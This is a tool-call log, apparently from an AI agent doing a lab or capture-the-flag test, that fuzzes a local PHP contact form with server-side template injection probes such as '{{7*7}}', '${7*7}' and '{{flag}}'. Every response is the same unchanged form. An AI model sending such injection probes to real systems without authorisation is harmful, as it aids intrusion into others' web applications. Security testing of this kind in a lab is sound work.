# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuEn1lRf0epkvRBAPawvDLBGDQ
- **Identifier**: contact_ssti_probe2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 6
delay-seconds: 0
form:
    email: a@b.c
    message: '{{params(p)}}'
    name: tester
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query: {}
redirect-times: 3
runtime_id: 0b137ef5-db3a-48ce-8ab3-c8ab05046f0b
save-packet: false
timeout: 10
url: http://127.0.0.1:32889/contact.php
variables:
    p:
        - normaltext
        - '{{7*7}}'
        - ${7*7}
        - <%= 7*7 %>
        - '{{flag}}'
        - '{{.}}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1214,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/contact.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32889\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\n\r\nemail=a%40b.c\u0026message=normaltext\u0026name=tester",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 294,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-249388214.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 1392,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32889/contact.php"
    },
    {
      "artifact_error": null,
      "body_size": 1214,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/contact.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32889\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 51\r\n\r\nemail=a%40b.c\u0026message=%7B%7B7%2A7%7D%7D\u0026name=tester",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 301,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1970295287.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 1392,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32889/contact.php"
    },
    {
      "artifact_error": null,
      "body_size": 1214,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/contact.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32889\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 48\r\n\r\nemail=a%40b.c\u0026message=%24%7B7%2A7%7D\u0026name=tester",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 298,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2413596112.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 1392,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32889/contact.php"
    },
    {
      "artifact_error": null,
      "body_size": 1214,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/contact.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32889\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 56\r\n\r\nemail=a%40b.c\u0026message=%3C%25%3D+7%2A7+%25%3E\u0026name=tester",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 306,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/

... [truncated 3104 tokens, 46129 bytes and 634 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

03cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 1392,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32889/contact.php"
    },
    {
      "artifact_error": null,
      "body_size": 1214,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/contact.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32889\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 47\r\n\r\nemail=a%40b.c\u0026message=%7B%7B.%7D%7D\u0026name=tester",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 297,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1710211378.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Wed, 02 Dec 2026 06:16:58 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1202\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eContact\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eContact Us\u003c/h1\u003e\n                \u003cform action=\"contact.php\" method=\"post\"\u003e\n            \u003clabel for=\"name\"\u003eName:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"name\" name=\"name\" required\u003e\n            \n            \u003clabel for=\"email\"\u003eEmail:\u003c/label\u003e\n            \u003cinput type=\"email\" id=\"email\" name=\"email\" required\u003e\n            \n            \u003clabel for=\"message\"\u003eMessage:\u003c/label\u003e\n            \u003ctextarea id=\"message\" name=\"message\" required\u003e\u003c/textarea\u003e\n            \n            \u003cinput type=\"submit\" value=\"Submit\"\u003e\n        \u003c/form\u003e\n            \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 1392,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32889/contact.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3326865235.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=6 ===
[info] [1/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=14ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32889/contact.php -> status=200, body=1214 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3326865235.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:6]

--- Request #1 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 9ms
request #1 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

email=a%40b.c&message=normaltext&name=tester
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-249388214.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #2 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 11ms
request #2 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

email=a%40b.c&message=%7B%7B7%2A7%7D%7D&name=tester
